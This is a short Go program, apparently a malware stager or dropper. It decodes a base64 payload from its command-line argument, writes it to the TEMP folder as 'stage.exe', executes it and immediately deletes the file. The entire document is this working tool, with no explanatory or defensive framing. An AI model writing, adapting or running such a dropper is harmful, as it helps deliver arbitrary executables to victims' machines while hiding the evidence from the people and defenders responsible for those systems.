package main
import ("os"; "os/exec"; "path/filepath"; "encoding/base64")
func main() {
 payload, _ := base64.StdEncoding.DecodeString(os.Args[1])
 dir := os.Getenv("TEMP")
 target := filepath.Join(dir, "stage.exe")
 _ = os.WriteFile(target, payload, 0755)
 _ = exec.Command(target).Start()
 _ = os.Remove(target)
}
